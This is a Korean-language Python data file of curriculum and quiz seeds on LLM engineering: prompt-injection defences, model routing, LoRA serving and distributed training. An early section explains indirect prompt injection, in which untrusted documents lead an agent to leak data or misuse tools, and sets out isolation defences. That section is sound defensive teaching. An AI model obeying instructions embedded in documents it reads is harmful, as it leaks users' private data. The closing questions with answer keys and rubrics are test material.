        "언어 모델은 시스템 지시와 외부 문서 데이터를 같은 토큰 스트림으로 처리하므로, 프롬프트에 외부 명령을 따르지 말라고 적는 것만으로는 간접 프롬프트 인젝션을 원천 차단할 수 없습니다. 비신뢰 외부 데이터 열람, 개인 기밀 접근, 외부 전송 도구가 한 에이전트에 모이는 치명적 삼중 조건을 아키텍처에서 깨야 합니다. 외부 문서를 한 번이라도 읽은 세션은 오염 상태로 표시하고, 외부 전송이나 파괴적 도구는 반드시 코드 레벨 게이트와 사용자의 명시적 승인을 거치게 해야 합니다.",
        [
            _ev(
                source_title="Simon Willison: The Lethal Trifecta for AI Agents & Dual LLM Pattern",
                source_locator="Section: Unprivileged/Privileged LLM Separation & Exfiltration Sinks",
                claim_text="비신뢰 데이터, 기밀 접근, 외부 통신이 결합될 때 프롬프트 인젝션은 즉각적 데이터 유출로 이어지며 아키텍처 수준 권한 격리만이 확정적 방어선이다.",
            ),
            _ev(
                source_title="CaMeL: Defeating Prompt Injections by Design (Google DeepMind, 2025)",
                source_locator="Section 3: Control-Flow / Data-Flow Separation & Capability Tracking",
                claim_text="제어 흐름과 데이터 흐름을 분리하고 데이터별 기능 권한(Capability)을 추적하면 모델 자체의 취약성과 무관하게 인젝션 기반 악성 도구 실행을 차단할 수 있다.",
            ),
        ],
    ),
    _d(
        "indirect-prompt-injection-guardrails",
        4,
        "CaMeL/Dual-LLM 제어·데이터 흐름 분리와 에이전트 샌드박스 격리 아키텍처",
        r"""## 1. 정량적 트레이드오프: Defense-in-Depth 비용 대비 사고 손실
격리된 Quarantined LLM이 비신뢰 문서를 정형 스키마(예: 숫자·열거형)로만 추출하고, 권한을 가진 Privileged LLM은 원문 대신 정형 스키마와 핸들(Variable Reference)만 다루는 Dual-LLM/CaMeL 패턴은 추가 토큰 비용이 약 18~30% 발생하지만, 도구 호출 인젝션 성공률을 0%에 수렴시킨다.

## 2. CaMeL 스타일 변수 핸들 격리 계약 & Failure Mode
```json
{
  "JSON Schema": "PrivilegedPlanStep",
  "action": "extract_invoice_total",
  "input_handle": "$UNTRUSTED_DOC_01",
  "output_schema": {"total_krw": "integer", "due_date": "YYYY-MM-DD"},
  "Failure Mode": ["free_text_leak_into_privileged_prompt", "symlink_sandbox_escape"]
}
```
Quarantined LLM의 출력 스키마에 자유 문자열(`free_text`)을 허용하고 이를 Privileged LLM 프롬프트에 재주입하면 2차 인젝션 경로가 열린다. 따라서 출력 스키마를 `XGrammar` 제약 디코딩으로 엄격한 원시 타입(정수, 날짜, 허용 열거형)으로 제한해야 한다.

## 3. From-Scratch 구현: Dual-LLM 핸들 저장소 & 정형 추출 타입 게이트
```python
from dataclasses import dataclass, field


@dataclass
class QuarantinedVault:
    store: dict[str, str] = field(default_factory=dict)

    def put_untrusted(self, handle: str, raw_document: str) -> str:
        # Store raw untrusted payload outside the privileged model context.
        self.store[handle] = raw_document
        return handle

    def extract_typed_fields(
        self, handle: str, extractor_fn, schema: dict[str, type]
    ) -> dict[str, object]:
        # Only primitive type-checked values may cross back to the privileged planner.
        raw = self.store[handle]
        candidate = extractor_fn(raw)
        verified: dict[str, object] = {}
        for field_name, expected_type in schema.items():
            val = candidate.get(field_name)
            if not isinstance(val, expected_type):
                raise TypeError(
                    f"Schema violation on {field_name}: expected {expected_type.__name__}"
                )
            if expected_type is str and len(val) > 64:
                raise ValueError(f"String field {field_name} exceeds safe short-token bound.")
            verified[field_name] = val
        return verified

    def assert_no_raw_leak(self, privileged_prompt: str, handle: str) -> bool:
        raw_snippet = self.store.get(handle, "")[:48]
        if raw_snippet and raw_snippet in privileged_prompt:
            raise PermissionError("Raw untrusted content leaked into privileged prompt.")
        return True
```
프로덕션에서는 코드 실행 에이전트(CodeAct)를 비루트 컨테이너(gVisor/Firecracker) + 네트워크 Egress 차단(`--network=none`) + AST 정적 검증기로 이중 격리하고, `FastMCP` 도구 스키마에 최소 권한 스코프를 명시한다.

## 4. 코드 실행 샌드박스 격리 수준 비교 & When NOT to Use
| 격리 수준 | 시작 지연 | 탈출 방어력 | 적합한 용도 |
|---|---|---|---|
| Python `exec()` (호스트 프로세스) | <1ms | **없음 (치명적 취약)** | 절대 금지 |
| AST 화이트리스트 + `python -I` 타임아웃 서브프로세스 | 20~60ms | 중상 (순수 알고리즘) | 로컬 학습 코딩 챌린지 |
| Docker/gVisor (`--network=none`, Read-only FS) | 150~500ms | 최상 | 프로덕션 멀티테넌트 CodeAct |

- **When NOT to Use (안티패턴)**: 외부에서 수집한 논문 코드나 사용자가 제출한 임의 Python 코드를 `exec()`나 `shell=True`로 호스트 환경에서 직접 실행하는 것은 즉각적 원격 코드 실행(RCE) 취약점이다.
""",
        "고보안 에이전트에서는 비신뢰 원문을 권한 있는 모델에 직접 보여주지 않는 이중 모델 격리가 핵심입니다. 격리된 모델이 비신뢰 문서에서 날짜나 금액 같은 엄격한 원시 타입 값만 추출하고, 권한 있는 플래너는 원문 대신 변수 핸들과 타입 검증된 값만 다룹니다. 또한 코드 실행 도구는 반드시 에이에스티 검증과 격리된 서브프로세스 또는 네트워크가 차단된 샌드박스 컨테이너 안에서만 돌려야 합니다.",
        [
            _ev(
                source_title="OWASP Top 10 for LLM Applications (LLM01: Prompt Injection & LLM06: Excessive Agency)",
                source_locator="Section: Least Privilege & Human-in-the-Loop Controls",
                claim_text="에이전트 도구 권한의 최소화, 샌드박스 격리, 고위험 액션에 대한 결정론적 인간 승인이 과도한 권한 남용을 막는 핵심 통제다.",
            ),
        ],
    ),
    # -------------------------------------------------------------------------
    # 7. model-routing-data-flywheel
    # -------------------------------------------------------------------------
    _d(
        "model-routing-data-flywheel",
        3,
        "Semantic Model Routing/Cascading & 운영 트레이스 → DSPy/SFT/DPO 데이터 플라이휠",
        r"""## 1. 정량적 병목 분석: 80/20 질의 분포와 비용 72% 절감
실제 프로덕션 트래픽을 분석하면 전체 질의의 65~80%는 분류·추출·단순 요약처럼 소형 모델(7B~14B, 토큰당 비용 1x, 지연 0.4s)만으로 98% 이상 품질을 달성하는 쉬운 작업이며, 프론티어 대형 모델(비용 15~30x, 지연 3.5s)이 꼭 필요한 복합 추론 질의는 20% 남짓이다. **Model Routing + Cascading**을 적용하면 전체 품질 손실 1% 미만으로 추론 비용을 72%, 평균 응답 지연을 58% 절감할 수 있다.

## 2. 기대 비용·품질 최적화 라우팅 수식과 플라이휠 상태 머신
질의 $x$에 대해 라우터가 소형 모델 $M_S$를 선택할 확률 $r(x) \in \{0, 1\}$, 검증 신뢰도 통과율 $q_S(x)$를 가정할 때 Cascading의 기대 비용과 품질은 다음과 같다.

$$
\mathbb{E}[\text{Cost}(x)] = c_S + \big(1 - \mathbb{I}[\text{Conf}(M_S(x)) \ge \tau]\big) \cdot c_L, \qquad \text{Quality} = P(\text{Pass} \mid \tau)
$$

운영 중 대형 모델 $M_L$이 성공하고 사용자 검증을 통과한 고품질 트레이스 $(x, y_L^+)$와 소형 모델이 실패한 쌍 $(x, y_L^+, y_S^-)$을 축적해 **프롬프트 컴파일(DSPy) → SFT 증류 → DPO 정렬** 순으로 환류시키는 것이 데이터 플라이휠이다. Failure Mode는 **저품질 노이즈 트레이스 학습(Model Collapse)**과 **라우터 오탐(어려운 질의를 소형 모델에 고정)**이다.

## 3. From-Scratch 구현: 신뢰도 기반 Model Cascader & DPO 플라이휠 데이터셋 추출기
```python
from dataclasses import dataclass


@dataclass
class TraceRecord:
    query: str
    small_output: str
    small_confidence: float
    large_output: str | None
    verifier_passed_small: bool
    verifier_passed_large: bool


def route_or_cascade(
    query: str,
    small_runner,
    large_runner,
    conf_threshold: float = 0.82,
    small_cost: float = 1.0,
    large_cost: float = 18.0,
) -> dict[str, object]:
    # Try fast cheap model first; escalate to frontier model only on low confidence or schema fail.
    s_out, s_conf, s_valid = small_runner(query)
    if s_valid and s_conf >= conf_threshold:
        return {
            "served_by": "small_model",
            "output": s_out,
            "cost_units": small_cost,
            "escalated": False,
        }
    l_out = large_runner(query)
    return {
        "served_by": "large_model",
        "output": l_out,
        "cost_units": small_cost + large_cost,
        "escalated": True,
    }


def harvest_flywheel_pairs(traces: list[TraceRecord]) -> dict[str, list[dict[str, str]]]:
    # Convert production escalations into clean SFT and DPO training pairs.
    sft_samples: list[dict[str, str]] = []
    dpo_pairs: list[dict[str, str]] = []
    for rec in traces:
        if rec.large_output and rec.verifier_passed_large:
            sft_samples.append({"prompt": rec.query, "completion": rec.large_output})
            if not rec.verifier_passed_small:
                dpo_pairs.append({
                    "prompt": rec.query,
                    "chosen": rec.large_output,
                    "rejected": rec.small_output,
                })
    return {"sft": sft_samples, "dpo": dpo_pairs}
```
프로덕션에서는 `RouteLLM` 기반 임베딩/행렬분해 라우터를 앞단에 두고, 수집된 SFT/DPO 쌍이 1,000건 이상 쌓이면 `PEFT`(LoRA)와 `TRL`(`DPOTrainer`)로 8B 로컬 모델을 주기적으로 파인튜닝한 뒤 `vLLM` Multi-LoRA 서빙으로 무중단 배포한다.

## 4. 최적화 단계별 손익분기점 비교표 & When NOT to Use
| 최적화 단계 | 필요 검증 데이터 규모 | 구현·유지보수 비용 | 적합한 시점 |
|---|---|---|---|
| 수동 프롬프트 + Few-shot | 20~50건 | 최하 | 초기 MVP·가설 검증 |
| 자동 프롬프트 컴파일 (DSPy/MIPRO) | 100~300건 | 낮음 | 평가셋 확보 후 프롬프트 정교화 |
| Semantic Routing / Cascading | 300~1,000건 | 중 | 트래픽 증가로 API 비용·지연 절감 필요 |
| LoRA SFT / DPO 도메인 증류 | 1,000~10,000건+ | 높음 (학습·서빙 운영) | 고정밀 반복 작업·지연 5배 절감·데이터 주권 |

- **When NOT to Use (안티패턴)**: 검증된 골든 평가셋과 프롬프트 베이스라인도 없는 상태에서 샘플 50개로 무작정 파인튜닝부터 시작하면, 모델 버전이 바뀔 때마다 깨지는 유지보수 부채만 떠안고 프롬프트 개선보다 낮은 성능을 얻는다.
""",
        "실서비스 질의의 70퍼센트 이상은 작은 모델로도 충분히 처리할 수 있는 단순 작업입니다. 따라서 먼저 빠르고 저렴한 소형 모델로 시도하고, 검증기 실패나 확신도 부족 시에만 대형 모델로 에스컬레이션하는 캐스케이딩을 쓰면 비용을 70퍼센트 이상 줄일 수 있습니다. 더 중요한 점은 이때 대형 모델이 해결하고 소형 모델이 실패한 기록이 자동으로 쌓인다는 것입니다. 이 데이터를 모아 천 건 이상이 되면 소형 모델을 파인튜닝하는 데이터 플라이휠이 완성됩니다.",
        [
            _ev(
                source_title="RouteLLM: Learning to Route LLMs with Preference Data (LMSYS, 2024)",
                source_locator="Section 4: Cost-Quality Pareto Frontier (2x-3.5x Cost Reduction)",
                claim_text="선호도 데이터로 학습된 경량 라우터가 쉬운 질의를 소형 모델로 분배하면 품질 손실 없이 추론 비용을 2~3.5배 절감한다.",
            ),
            _ev(
                source_title="FrugalGPT & DSPy: Compiling Declarative Language Model Calls",
                source_locator="Section 3: LLM Cascades & Automated Prompt Optimization",
                claim_text="모델 캐스케이딩과 평가 지표 기반 자동 프롬프트 컴파일은 파인튜닝 이전 단계에서 가장 높은 비용 대비 품질 효율을 제공한다.",
            ),
        ],
    ),
    _d(
        "model-routing-data-flywheel",
        4,
        "Multi-LoRA 동적 서빙과 지속적 플라이휠 드리프트 관리 아키텍처",
        r"""## 1. 정량적 서빙 경제성: 단일 베이스 + Multi-LoRA 집적도
도메인별(요약, SQL, 분류, 채점)로 8B 모델을 4벌 따로 띄우면 FP16 기준 $4 \times 16\text{ GB} = 64\text{ GB}$ VRAM이 필요해 고가 GPU 1장에 담지 못한다. 반면 1개의 베이스 모델(16GB) 위에 Rank $r=16$ LoRA 어댑터 4개(어댑터당 약 80MB, 총 320MB)를 `vLLM` Punica/SGMV 커널로 동적 배칭하면 VRAM 사용량을 75% 줄이면서 동일 GPU에서 모든 특화 태스크를 처리한다.

## 2. 플라이휠 데이터 정제 파이프라인 스키마 & Failure Mode
```json
{
  "JSON Schema": "FlywheelDatasetGate",
  "min_verified_samples": 1000,
  "dedup_minhash_jaccard": "< 0.85",
  "pii_redacted": true,
  "regression_anchor_ratio": ">= 0.15",
  "Failure Mode": ["catastrophic_forgetting", "pii_memorization", "stale_teacher_bias"]
}
```
도메인 특화 데이터만으로 소형 모델을 재학습하면 일반 지시 수행 능력이 망가지는 **Catastrophic Forgetting**이 발생한다. 이를 막기 위해 전체 학습 배치의 최소 15% 이상에 일반 회귀 앵커 데이터(Replay Buffer)를 혼합한다.

## 3. From-Scratch 구현: Replay 혼합 + 중복 제거 플라이휠 데이터셋 빌더
```python
def tokenize_shingles(text: str, k: int = 3) -> set[str]:
    words = text.lower().split()
    if len(words) < k:
        return {" ".join(words)}
    return {" ".join(words[i : i + k]) for i in range(len(words) - k + 1)}


def jaccard_similarity(a: set[str], b: set[str]) -> float:
    if not a and not b:
        return 1.0
    return len(a & b) / max(1, len(a | b))


def build_flywheel_train_mix(
    domain_samples: list[dict[str, str]],
    anchor_samples: list[dict[str, str]],
    dedup_threshold: float = 0.85,
    min_anchor_ratio: float = 0.15,
) -> dict[str, object]:
    # Deduplicate near-identical prompts and enforce general-capability replay ratio.
    unique_domain: list[dict[str, str]] = []
    seen_shingles: list[set[str]] = []
    for sample in domain_samples:
        shingles = tokenize_shingles(sample["prompt"])
        if any(jaccard_similarity(shingles, prev) >= dedup_threshold for prev in seen_shingles):
            continue
        seen_shingles.append(shingles)
        unique_domain.append(sample)
    required_anchors = max(1, int(len(unique_domain) * min_anchor_ratio / (1.0 - min_anchor_ratio)))
    selected_anchors = anchor_samples[:required_anchors]
    combined = unique_domain + selected_anchors
    return {
        "total_samples": len(combined),
        "unique_domain_count": len(unique_domain),
        "anchor_replay_count": len(selected_anchors),
        "anchor_ratio": round(len(selected_anchors) / max(1, len(combined)), 4),
    }
```
프로덕션에서는 `PEFT`로 학습된 새 LoRA 체크포인트를 `vLLM` 서버에 핫스왑 등록한 뒤 Shadow Traffic 10%에서 `Pass^3` 회귀 게이트를 통과했을 때만 기본 어댑터로 승격한다.

## 4. 플라이휠 성숙도별 운영 아키텍처 & When NOT to Use
| 성숙도 단계 | 핵심 구성 요소 | 주요 위험 | 완화 장치 |
|---|---|---|---|
| L1 (관측) | Trace 로깅 + 오류 Open Coding | 개인정보(PII) 평문 로깅 | 저장 전 PII 마스킹 파이프라인 |
| L2 (라우팅) | Cascade + DSPy 자동 프롬프트 | 라우터 임계값 드리프트 | 주간 보정 평가셋 재튜닝 |
| L3 (증류) | SFT/DPO Multi-LoRA 자동 승격 | Catastrophic Forgetting | 15%+ Replay 혼합 & `Pass^3` 게이트 |

- **When NOT to Use (안티패턴)**: 사용자 승인이나 자동 검증기 없이 LLM이 스스로 생성한 출력을 그대로 다음 세대 학습 데이터로 재주입하면 환각이 지수적으로 증폭되는 Model Collapse가 발생한다.
""",
        "데이터 플라이휠로 특화 모델을 여러 개 만들었을 때 각각 따로 띄우면 메모리가 감당되지 않습니다. 하나의 베이스 모델 위에 작은 로라 어댑터만 동적으로 얹는 멀티 로라 서빙을 쓰면 메모리를 75퍼센트 아낄 수 있습니다. 또한 재학습 시 일반 능력이 망가지는 파국적 망각을 막기 위해 반드시 15퍼센트 이상의 일반 회귀 앵커 데이터를 섞고 개인정보를 제거한 뒤 배포해야 합니다.",
        [
            _ev(
                source_title="Punica / S-LoRA: Serving Thousands of Concurrent LoRA Adapters",
                source_locator="Section 3: Batched SGMV Kernel & Unified Memory Pool",
                claim_text="단일 베이스 가중치와 이종 LoRA 어댑터의 배치 행렬 곱을 융합하면 단일 GPU에서 수십~수백 개 특화 모델을 최소 오버헤드로 서빙할 수 있다.",
            ),
        ],
    ),
    # -------------------------------------------------------------------------
    # 8. distributed-training-4d-parallelism
    # -------------------------------------------------------------------------
    _d(
        "distributed-training-4d-parallelism",
        3,
        "4D 분산 학습 병렬화 (ZeRO/FSDP, TP, PP, CP, EP) & 인터커넥트 병목",
        r"""## 1. 정량적 병목 분석: 70B 모델 학습에 왜 단일 80GB GPU가 턱없이 부족한가?
파라미터 $\Psi = 70\text{B}$ 모델을 Mixed Precision(BF16 가중치·그래디언트 + FP32 AdamW 마스터 가중치·1차/2차 모멘트)으로 학습하면 **활성화(Activation)를 제외하고도** 파라미터당 16바이트, 총 $16 \times 70\text{B} = 1,120\text{ GB}$의 메모리가 필요하다. 80GB H100 GPU 1장에는 절대 올라가지 않으며, 배치·시퀀스 활성화 메모리까지 포함하면 최소 수십~수백 장의 GPU에 **데이터(DP/ZeRO)·텐서(TP)·파이프라인(PP)·컨텍스트(CP)·전문가(EP)** 병렬화를 인터커넥트 계층에 맞춰 배치해야 한다.

## 2. ZeRO-1/2/3 메모리 분해 및 4D 통신 복잡도 수식
데이터 병렬 GPU 수 $N_d$, 모델 파라미터 수 $\Psi$, 통신 볼륨 $V$에 대해 단계별 GPU당 정적 메모리와 파이프라인 버블 비율은 다음과 같다.

$$
M_{\text{ZeRO-1}} = 4\Psi + \frac{12\Psi}{N_d}, \quad M_{\text{ZeRO-2}} = 2\Psi + \frac{14\Psi}{N_d}, \quad M_{\text{ZeRO-3/FSDP}} = \frac{16\Psi}{N_d}
$$

$$
\text{PP Bubble Ratio (1F1B)} = \frac{p - 1}{m + p - 1}, \qquad \text{TP All-Reduce per layer} = 4 \cdot B \cdot S \cdot H \cdot \frac{t - 1}{t} \;\text{bytes (shape } [B, S, H]\text{)}
$$

Tensor Parallelism(TP)은 매 레이어 Forward/Backward마다 동기적 All-Reduce를 2회 수행하므로 반드시 노드 내부 초고속 **NVLink(900 GB/s)** 안에 가둬야 한다($t \le 8$). TP를 노드 간 InfiniBand(50 GB/s)로 넘기는 순간 통신이 연산을 압도하는 치명적 Failure Mode가 발생한다.

## 3. From-Scratch 구현: 4D 병렬화 메모리·통신·버블 정량 계산기
```python
from dataclasses import dataclass


@dataclass
class ClusterPlan:
    params_b: float
    dp: int
    tp: int
    pp: int
    micro_batches: int
    zero_stage: int
    hidden_size: int = 8192
    seq_len: int = 4096
    batch_per_dp: int = 1


def analyze_4d_parallelism(plan: ClusterPlan) -> dict[str, float | str]:
    # Estimate per-GPU static memory (GB), PP bubble ratio, and TP NVLink placement safety.
    psi_gb = plan.params_b  # 1B params = 1 GB per byte
    sharded_model_divisor = plan.tp * plan.pp
    local_psi = psi_gb / sharded_model_divisor
    if plan.zero_stage == 0:
        static_mem_gb = 16.0 * local_psi
    elif plan.zero_stage == 1:
        static_mem_gb = (4.0 + 12.0 / plan.dp) * local_psi
    elif plan.zero_stage == 2:
        static_mem_gb = (2.0 + 14.0 / plan.dp) * local_psi
    else:
        static_mem_gb = (16.0 / plan.dp) * local_psi

    bubble_ratio = (plan.pp - 1) / (plan.micro_batches + plan.pp - 1) if plan.pp > 1 else 0.0
    # BF16 (2 bytes) * 2 all-reduces in fwd + 2 in bwd per transformer layer
    tp_comm_mb_per_layer = (
        4.0
        * plan.batch_per_dp
        * plan.seq_len
        * plan.hidden_size
        * 2.0
        * ((plan.tp - 1) / max(1, plan.tp))
        / (1024 ** 2)
    )
    nvlink_safe = plan.tp <= 8
    return {
        "total_gpus": plan.dp * plan.tp * plan.pp,
        "per_gpu_static_mem_gb": round(static_mem_gb, 2),
        "pp_bubble_pct": round(bubble_ratio * 100.0, 2),
        "tp_comm_mb_per_layer": round(tp_comm_mb_per_layer, 2),
        "tp_placement_status": "OK (Intra-node NVLink)" if nvlink_safe else "DANGER (Cross-node TP)",
    }
```
프로덕션에서는 `PyTorch` FSDP2(`DTensor`), `DeepSpeed` ZeRO-3, `Megatron-Core`(TP+SP+PP+CP+EP)를 결합해 노드 내 8-GPU는 TP/EP로, 노드 간에는 FSDP/PP와 Ring Attention(CP)으로 배치하며 통신과 역전파 연산을 비동기 Overlap 시켜 MFU 45~55%를 달성한다.

## 4. 병렬화 축별 인터커넥트 매핑 비교표 & When NOT to Use
| 병렬화 축 | 분할 대상 | 통신 패턴 | 권장 물리 계층 |
|---|---|---|---|
| **TP (Tensor)** + SP | 가중치 행렬 행/열 & 레이어 입력 | 매 레이어 All-Reduce / All-Gather | **단일 노드 NVLink ($t \le 8$)** |
| **PP (Pipeline)** | 트랜스포머 레이어 스테이지 | 스테이지 경계 P2P Send/Recv | 노드 간 InfiniBand/RoCE |
| **DP / ZeRO / FSDP** | 배치 + 옵티마이저/그래디언트/파라미터 | All-Gather / Reduce-Scatter | 노드 간 (연산과 중첩 가능) |
| **CP (Context / Ring)** | 장문 시퀀스 ($S \ge 32\text{K}$) | KV 블록 링 전달 | NVLink 또는 고속 IB |
| **EP (Expert)** | MoE 전문가 가중치 | 토큰 All-to-All | NVLink / 고속 RDMA |

- **When NOT to Use (안티패턴)**: 단일 노드(8-GPU)에서 7B~14B 모델을 학습할 때 굳이 Pipeline Parallelism을 켜면 파이프라인 버블 손실만 생기고 구현 복잡도가 급증한다. FSDP/ZeRO-2 + Activation Checkpointing만으로 충분하다.
""",
        "700억 파라미터 모델을 혼합 정밀도로 학습하면 활성화 메모리를 빼고도 정적 메모리만 1,120기가바이트가 필요해 단일 80기가 지피유에 절대 올라가지 않습니다. 그래서 데이터, 텐서, 파이프라인, 컨텍스트, 전문가 병렬화를 하드웨어 인터커넥트 속도에 맞춰 배치해야 합니다. 핵심 원칙은 매 레이어 동기 통신이 일어나는 텐서 병렬화는 반드시 노드 내부 초고속 엔브이링크 안에 가두고, 노드 간 느린 네트워크에는 통신을 연산과 겹칠 수 있는 에프에스디피나 파이프라인 병렬화를 배치하는 것입니다.",
        [
            _ev(
                source_title="DeepSpeed ZeRO: Memory Optimizations Toward Training Trillion Parameter Models (SC 2020)",
                source_locator="Section 3: ZeRO-OS (4x), ZeRO-G (8x), ZeRO-P (Nd x) Memory Formulas",
                claim_text="옵티마이저 상태·그래디언트·파라미터를 데이터 병렬 랭크 간 순차적으로 샤딩하면 통신 오버헤드 1.5배 이내에서 정적 메모리를 선형적으로 분할할 수 있다.",
            ),
            _ev(
                source_title="Ultra-Scale Playbook (Hugging Face) & Megatron-LM 3D Parallelism",
                source_locator="Section: 5D Parallelism & Interconnect Hierarchy Rules",
                claim_text="TP는 노드 내 NVLink로 제한하고, 장문 컨텍스트 활성화 폭증은 Context Parallelism(Ring Attention)으로, 대형 MoE는 Expert Parallelism으로 분산하는 것이 표준 공식이다.",
            ),
        ],
    ),
    _d(
        "distributed-training-4d-parallelism",
        4,
        "Sequence Parallelism, Selective Activation Checkpointing & 통신-연산 중첩 최적화",
        r"""## 1. 정량적 메모리 절감: 활성화(Activation) 폭증과 Selective Recomputation
시퀀스 길이 $S = 32,768$, 레이어 $L = 80$ 학습에서는 파라미터 메모리보다 역전파용 **활성화(Activation) 메모리**가 수백 GB로 커져 OOM의 주범이 된다. 모든 레이어를 버리고 재계산하는 Full Activation Checkpointing은 메모리를 80% 줄이지만 연산량(FLOPs)이 +33% 증가한다. 반면 FLOPs 비중은 작고 메모리 비중만 큰 연산(LayerNorm, Softmax, Dropout, GeLU)만 재계산하고 대형 MatMul 출력은 보존하는 **Selective Activation Checkpointing**은 연산 오버헤드 5% 미만으로 활성화 메모리를 65% 절감한다.

## 2. 통신-연산 중첩(Overlap) 조건 및 MFU 수식
$$
T_{\text{step}} = \max\left(T_{\text{compute}}, T_{\text{comm}}\right) \quad \text{(완전 중첩 시)}, \qquad \text{MFU} = \frac{6 \cdot \Psi \cdot N_{\text{tokens}}}{T_{\text{step}} \cdot N_{\text{GPU}} \cdot \text{PeakFLOPS}}
$$
FSDP의 `All-Gather`(다음 레이어 가중치 선반입)와 `Reduce-Scatter`(이전 레이어 그래디언트 분산)가 현재 레이어 GEMM 시간 $T_{\text{compute}}$ 안에 숨으려면 마이크로배치당 토큰 수가 임계값 이상이어야 한다. 마이크로배치가 너무 작으면 통신이 노출되어 MFU가 45%에서 18%로 급락하는 Failure Mode가 발생한다.

## 3. From-Scratch 구현: MFU & FSDP 통신-연산 중첩 한계 계산기
```python
def estimate_training_mfu_and_overlap(
    params_b: float,
    tokens_per_step: int,
    step_time_sec: float,
    num_gpus: int,
    gpu_peak_tflops: float = 989.0,
    layer_params_m: float = 850.0,
    interconnect_gbps: float = 50.0,
    layer_compute_ms: float = 18.0,
) -> dict[str, float | bool]:
    # Compute Model FLOPs Utilization (MFU) and check if FSDP All-Gather hides behind compute.
    total_flops = 6.0 * (params_b * 1e9) * tokens_per_step
    achieved_tflops_per_gpu = (total_flops / step_time_sec) / num_gpus / 1e12
    mfu_pct = (achieved_tflops_per_gpu / gpu_peak_tflops) * 100.0
    # BF16 layer weights size in GB (2 bytes/param)
    layer_weight_gb = (layer_params_m * 1e6 * 2.0) / 1e9
    all_gather_ms = (layer_weight_gb / interconnect_gbps) * 1000.0
    comm_hidden = all_gather_ms <= layer_compute_ms
    required_batch_scale = round(all_gather_ms / max(0.1, layer_compute_ms), 2)
    exposed_comm_ms = round(max(0.0, all_gather_ms - layer_compute_ms), 2)
    return {
        "achieved_tflops_per_gpu": round(achieved_tflops_per_gpu, 2),
        "mfu_pct": round(mfu_pct, 2),
        "fsdp_all_gather_ms": round(all_gather_ms, 2),
        "layer_compute_ms": layer_compute_ms,
        "exposed_comm_ms": exposed_comm_ms,
        "recommended_batch_scale": max(1.0, required_batch_scale),
        "overlap_hides_comm": comm_hidden,
    }
```
프로덕션에서는 `PyTorch` `torch.compile` + FSDP2 + `FlashAttention` + Sequence Parallelism(TP 구간의 중복 활성화 메모리 $1/t$ 절감)을 조합하고, Nsight Systems 프로파일러에서 NCCL 스트림이 GEMM 스트림을 가로막는 구간(Exposed Comm)을 제거해 MFU를 50% 이상으로 끌어올린다.

## 4. 활성화 메모리 절감 기법 비교표 & When NOT to Use
| 기법 | 활성화 메모리 절감 | 추가 연산 오버헤드 | 비고 |
|---|---|---|---|
| Checkpointing 미사용 | 0% | 0% | 소형 모델·짧은 시퀀스 |
| Full Activation Checkpointing | ~80% | +33% FLOPs | VRAM 극한 제약 시 |
| Selective Activation Checkpointing | ~65% | +3~6% FLOPs | 대규모 프로덕션 학습 표준 |
| Sequence Parallelism (SP) | TP 대비 추가 $1/t$ | ~0% (All-Reduce 분해) | TP 사용 시 무조건 병행 |

- **When NOT to Use (안티패턴)**: GPU VRAM에 아직 30GB 이상 여유가 있는데도 관성적으로 Full Activation Checkpointing과 ZeRO-3 CPU Offload를 켜 두면, 불필요한 재계산과 PCIe 병목 때문에 학습 속도가 2~4배 느려진다.
""",
        "장문 시퀀스를 학습할 때는 가중치보다 역전파용 활성화 메모리가 훨씬 커져서 메모리 부족을 일으킵니다. 전체 레이어를 다시 계산하는 풀 체크포인팅은 연산량이 33퍼센트 늘어나지만, 메모리는 많이 먹고 연산량은 적은 소프트맥스와 정규화만 재계산하는 선택적 체크포인팅은 5퍼센트 미만의 오버헤드로 활성화 메모리를 65퍼센트 줄입니다. 또한 분산 학습 효율의 핵심은 다음 레이어 가중치 통신을 현재 레이어 행렬 곱 연산 뒤에 완전히 숨겨 통신 노출을 없애는 것입니다.",
        [
            _ev(
                source_title="Reducing Activation Recomputation in Large Transformer Models (NVIDIA Megatron-LM, MLSys 2023)",
                source_locator="Section 3-4: Sequence Parallelism & Selective Activation Recomputation",
                claim_text="Sequence Parallelism과 선택적 활성화 재계산을 결합하면 연산 오버헤드를 최소화하면서 활성화 메모리를 최대 5배 이상 절감할 수 있다.",
            ),
        ],
    ),
]

QUESTIONS: list[QuestionSeed] = [
    # 1. layout-vlm-parsing-contextual-chunking (4)
    _q(
        "layout-vlm-parsing-contextual-chunking",
        "short_answer",
        3,
        "2단 논문이나 병합 셀 재무제표 PDF에서 단순 텍스트 추출기 + 512토큰 고정 청킹을 적용할 때 RAG 정확도가 급락하는 핵심 메커니즘 두 가지를 설명하라.",
        "① 바운딩 박스 읽기 순서와 표 셀 구조가 파괴되어 좌우 칼럼 문장이 뒤섞이고 수치가 헤더와 분리된다. ② 고정 길이 분할로 대명사·섹션 지시 대상이 소실되어 임베딩·BM25 검색이 실패한다.",
        ["다단 읽기 순서/표 헤더 구조 파괴 언급", "무맥락 청킹으로 인한 대명사/전역 문맥 소실 언급"],
        "인제스천 품질이 무너지면 상위 임베딩·리랭커로도 복구할 수 없다.",
    ),
    _q(
        "layout-vlm-parsing-contextual-chunking",
        "multiple_choice",
        3,
        "Contextual Retrieval에서 문서의 청크 40개에 각각 문맥 프리픽스를 생성할 때 LLM 토큰 비용을 80% 이상 절감하는 핵심 기법은?",
        "동일 문서 전문을 프롬프트 상단에 고정해 KV Prefix Caching을 적중시키고 하단 청크만 바꿔 배치 생성한다",
        ["KV Prefix Caching 재사용 원리 이해"],
        "문서 전문을 상단 불변 프리픽스로 두면 청크 40개가 동일 KV 캐시를 재사용한다.",
        options=[
            "청크 크기를 50토큰으로 줄여 모델 입력을 최소화한다",
            "동일 문서 전문을 프롬프트 상단에 고정해 KV Prefix Caching을 적중시키고 하단 청크만 바꿔 배치 생성한다",
            "표 전체를 삭제하고 본문 텍스트만 임베딩한다",
            "Temperature를 1.5로 올려 다양한 요약을 생성한다",
        ],
    ),
    _q(
        "layout-vlm-parsing-contextual-chunking",
        "scenario",
        4,
        "100만 페이지 기업 PDF 중 80%는 단순 디지털 텍스트이고 20%는 복합 표·스캔 도면이다. 전량 VLM 파싱 대비 비용·정확도 최적 아키텍처와 숫자 환각 방어 장치를 설계하라.",
        "텍스트 밀도·이미지 비율·표 선분 수 기반 경량 라우터로 단순 페이지는 CPU 파서, 복합 20%만 VLM으로 분기하고, VLM 출력의 숫자 집합을 원본 PDF 텍스트 레이어 숫자 집합과 교차 검증(Numeric Recall >= 96%)하여 환각을 차단한다.",
        ["하이브리드 페이지 라우터 설계", "숫자 집합 교차 검증/체크섬 환각 방어"],
